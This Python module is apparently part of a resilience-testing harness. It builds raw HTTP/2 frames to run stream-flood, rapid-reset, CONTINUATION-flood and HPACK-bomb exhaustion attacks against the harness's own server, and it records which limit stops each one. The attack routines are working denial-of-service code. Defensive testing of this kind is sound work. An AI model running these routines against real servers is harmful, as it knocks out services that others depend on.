"""Raw HTTP/2 frame client for the connection-level exhaustion attacks.

The standard library has no HTTP/2 client, and the attacks need frame-level
control anyway: open streams without ending them, reset streams immediately
after opening, continue a header block past its bound, and send an HPACK block
that expands far beyond its wire size. Every frame is built here from RFC 7540
and RFC 7541 primitives and sent over the harness's own TLS connection. The
functions return what the server answered (RST_STREAM error codes, GOAWAY,
connection close) so the harness can name the limit that stopped the attack.
"""

import struct
import time

from resource_exhaustion_lib import open_tls
import resource_exhaustion_hpack as hpack

CLIENT_PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
FRAME_DATA, FRAME_HEADERS, FRAME_RST_STREAM, FRAME_SETTINGS = 0, 1, 3, 4
FRAME_GOAWAY, FRAME_CONTINUATION = 7, 9
FLAG_END_STREAM, FLAG_END_HEADERS, FLAG_ACK = 0x1, 0x4, 0x1
MAX_FRAME = 16384
ERROR_NAMES = {
    0: "NO_ERROR", 1: "PROTOCOL_ERROR", 2: "INTERNAL_ERROR", 3: "FLOW_CONTROL_ERROR",
    5: "STREAM_CLOSED", 6: "FRAME_SIZE_ERROR", 7: "REFUSED_STREAM", 8: "CANCEL",
    9: "COMPRESSION_ERROR", 11: "ENHANCE_YOUR_CALM", 13: "HTTP_1_1_REQUIRED",
}


def frame(frame_type: int, flags: int, stream: int, payload: bytes = b"") -> bytes:
    """Encode one HTTP/2 frame header and payload."""
    length = len(payload).to_bytes(3, "big")
    stream_id = struct.pack(">I", stream & 0x7FFFFFFF)
    return length + bytes([frame_type, flags]) + stream_id + payload


def hpack_int(value: int, prefix_bits: int, first: int) -> bytes:
    """Encode an HPACK integer with the given prefix width and first-byte bits."""
    mask = (1 << prefix_bits) - 1
    if value < mask:
        return bytes([first | value])
    out = bytearray([first | mask])
    value -= mask
    while value >= 128:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def hpack_string(raw: bytes) -> bytes:
    """Encode an HPACK string literal (no Huffman coding)."""
    return hpack_int(len(raw), 7, 0x00) + raw


def hpack_literal(name: bytes, value: bytes, index: int = 0) -> bytes:
    """Encode a literal header field: 0=no indexing, 1=without, 2=incremental."""
    if index == 2:
        return b"\x40" + hpack_string(name) + hpack_string(value)
    if index == 1:
        return b"\x10" + hpack_string(name) + hpack_string(value)
    return b"\x00" + hpack_string(name) + hpack_string(value)


def hpack_indexed(index: int) -> bytes:
    """Encode an indexed header field referencing the static or dynamic table."""
    return hpack_int(index, 7, 0x80)


def base_request_headers(host: str, path: bytes = b"/") -> bytes:
    """Encode :method POST, :scheme https, :path and :authority as an HPACK block."""
    return (hpack_indexed(3) + hpack_indexed(7) + hpack_literal(b":path", path)
            + hpack_literal(b":authority", host.encode()))


def header_frames(stream: int, block: bytes) -> bytes:
    """Wrap a header block in a HEADERS frame plus CONTINUATION frames as needed."""
    if len(block) <= MAX_FRAME:
        return frame(FRAME_HEADERS, FLAG_END_HEADERS, stream, block)
    out = [frame(FRAME_HEADERS, 0, stream, block[:MAX_FRAME])]
    offset = MAX_FRAME
    while offset < len(block):
        piece = block[offset:offset + MAX_FRAME]
        offset += MAX_FRAME
        flags = FLAG_END_HEADERS if offset >= len(block) else 0
        out.append(frame(FRAME_CONTINUATION, flags, stream, piece))
    return b"".join(out)


class H2Connection:
    """One TLS HTTP/2 connection to the harness's Aegis HTTPS listener."""

    def __init__(self, port: int, host: str, timeout: float = 10.0) -> None:
        self.sock = open_tls(port, host, timeout=timeout, alpn=["h2"])
        self.sock.settimeout(timeout)
        if self.sock.selected_alpn_protocol() != "h2":
            self.sock.close()
            raise AssertionError("server did not negotiate h2 over ALPN")
        self.buffer = b""
        self.sock.sendall(CLIENT_PREFACE + frame(FRAME_SETTINGS, 0, 0, b""))

    def send(self, data: bytes) -> None:
        """Send raw frame bytes; raises OSError when the peer already closed."""
        self.sock.sendall(data)

    def drain(self, timeout: float = 0.05) -> list[dict]:
        """Read whatever frames have arrived within timeout and parse them."""
        frames: list[dict] = []
        self.sock.settimeout(timeout)
        for _ in range(64):
            try:
                chunk = self.sock.recv(65536)
            except OSError:
                break
            if not chunk:
                self.buffer = b""
                break
            self.buffer += chunk
            frames.extend(self._parse())
        frames.extend(self._parse())
        return frames

    def _parse(self) -> list[dict]:
        """Parse complete frames from the receive buffer; keep a partial tail."""
        frames: list[dict] = []
        while len(self.buffer) >= 9:
            length = int.from_bytes(self.buffer[:3], "big")
            if len(self.buffer) < 9 + length:
                break
            frame_type = self.buffer[3]
            flags = self.buffer[4]
            stream = int.from_bytes(self.buffer[5:9], "big")
            payload = self.buffer[9:9 + length]
            self.buffer = self.buffer[9 + length:]
            frames.append({"type": frame_type, "flags": flags, "stream": stream, "payload": payload})
        return frames

    def close(self) -> None:
        """Close the TLS socket."""
        self.sock.close()


def summarize_frames(frames: list[dict], sent: int, extra: dict | None = None) -> dict:
    """Count RST_STREAM, GOAWAY and other server responses in parsed frames."""
    reset_codes: dict[str, int] = {}
    goaway = None
    for item in frames:
        if item["type"] == FRAME_RST_STREAM and len(item["payload"]) >= 4:
            code = int.from_bytes(item["payload"][:4], "big")
            name = ERROR_NAMES.get(code, f"code-{code}")
            reset_codes[name] = reset_codes.get(name, 0) + 1
        elif item["type"] == FRAME_GOAWAY and len(item["payload"]) >= 8:
            code = int.from_bytes(item["payload"][4:8], "big")
            goaway = ERROR_NAMES.get(code, f"code-{code}")
    out = {"sent": sent, "rst_stream": reset_codes, "goaway": goaway or "none"}
    if extra:
        out.update(extra)
    return out


def _assemble_header_blocks(frames: list[dict]) -> list[bytes]:
    """Assemble HEADERS and CONTINUATION payloads into complete header blocks."""
    blocks: list[bytes] = []
    stream = 0
    pending = bytearray()
    open_block = False
    for item in frames:
        if item["type"] == FRAME_HEADERS:
            if open_block:
                blocks.append(bytes(pending))
            pending = bytearray(item["payload"])
            stream = item["stream"]
            open_block = not (item["flags"] & FLAG_END_HEADERS)
            if not open_block:
                blocks.append(bytes(pending))
        elif item["type"] == FRAME_CONTINUATION and open_block and item["stream"] == stream:
            pending.extend(item["payload"])
            if item["flags"] & FLAG_END_HEADERS:
                blocks.append(bytes(pending))
                open_block = False
    if open_block:
        blocks.append(bytes(pending))
    return blocks


def response_status(frames: list[dict]) -> int:
    """Decode the :status from the server's response HEADERS frames, or 0."""
    return hpack.response_status(_assemble_header_blocks(frames))


def stream_flood(port: int, host: str, streams: int, hold_seconds: float) -> dict:
    """Open POST streams without END_STREAM and hold them open."""
    conn = H2Connection(port, host)
    collected: list[dict] = []
    closed = False
    try:
        for index in range(streams):
            stream = 2 * index + 1
            try:
                conn.send(header_frames(stream, base_request_headers(host)))
            except OSError:
                closed = True
                break
            if index % 25 == 0:
                collected.extend(conn.drain(0.005))
        time.sleep(hold_seconds)
        collected.extend(conn.drain(0.5))
    finally:
        conn.close()
    return summarize_frames(collected, streams, {"closed_early": closed})


def rapid_reset(port: int, host: str, cycles: int) -> dict:
    """Open and immediately reset streams; return how far the server allowed it."""
    conn = H2Connection(port, host)
    collected: list[dict] = []
    sent = 0
    stopped = False
    try:
        for index in range(cycles):
            stream = 2 * index + 1
            try:
                conn.send(header_frames(stream, base_request_headers(host))
                          + frame(FRAME_RST_STREAM, 0, stream, (8).to_bytes(4, "big")))
            except OSError:
                stopped = True
                break
            sent += 1
            if index % 50 == 0:
                collected.extend(conn.drain(0.005))
        collected.extend(conn.drain(0.5))
    finally:
        conn.close()
    return summarize_frames(collected, sent, {"closed_early": stopped})


def continuation_flood(port: int, host: str, max_frames: int) -> dict:
    """Start a header block, then send CONTINUATION frames until refused."""
    conn = H2Connection(port, host)
    collected: list[dict] = []
    block = base_request_headers(host)
    payload = hpack_literal(b"x-pad", b"v") * 900
    sent_real = 0
    conn.send(frame(FRAME_HEADERS, 0, 1, block))
    try:
        for _ in range(max_frames):
            piece = (payload[:MAX_FRAME] if len(payload) > MAX_FRAME else payload)
            try:
                conn.send(frame(FRAME_CONTINUATION, 0, 1, piece))
            except OSError:
                break
            sent_real += 1
            if sent_real % 8 == 0:
                collected.extend(conn.drain(0.01))
                if any(item["type"] == FRAME_GOAWAY for item in collected):
                    break
        collected.extend(conn.drain(0.5))
    finally:
        conn.close()
    return summarize_frames(collected, sent_real, {"frame_bytes": len(payload[:MAX_FRAME])})


def hpack_bomb(port: int, host: str, repeats: int) -> dict:
    """Insert one large indexed header, then reference it `repeats` times."""
    conn = H2Connection(port, host)
    collected: list[dict] = []
    value = b"A" * 4000
    setup = (hpack_indexed(3) + hpack_indexed(7) + hpack_literal(b":path", b"/")
             + hpack_literal(b":authority", host.encode())
             + hpack_literal(b"x-bomb", value, index=2))
    block = setup + hpack_indexed(62) * repeats
    try:
        conn.send(header_frames(1, block))
        collected.extend(conn.drain(0.5))
    finally:
        conn.close()
    expanded = len(setup) + repeats * (len(b"x-bomb") + len(value) + 32)
    responses = sum(1 for item in collected if item["type"] == FRAME_HEADERS)
    response_bytes = sum(len(item["payload"]) for item in collected if item["type"] == FRAME_DATA)
    return summarize_frames(collected, repeats, {
        "wire_bytes": len(block), "expanded_bytes": expanded,
        "response_headers": responses, "response_data_bytes": response_bytes,
        "response_status": response_status(collected)})
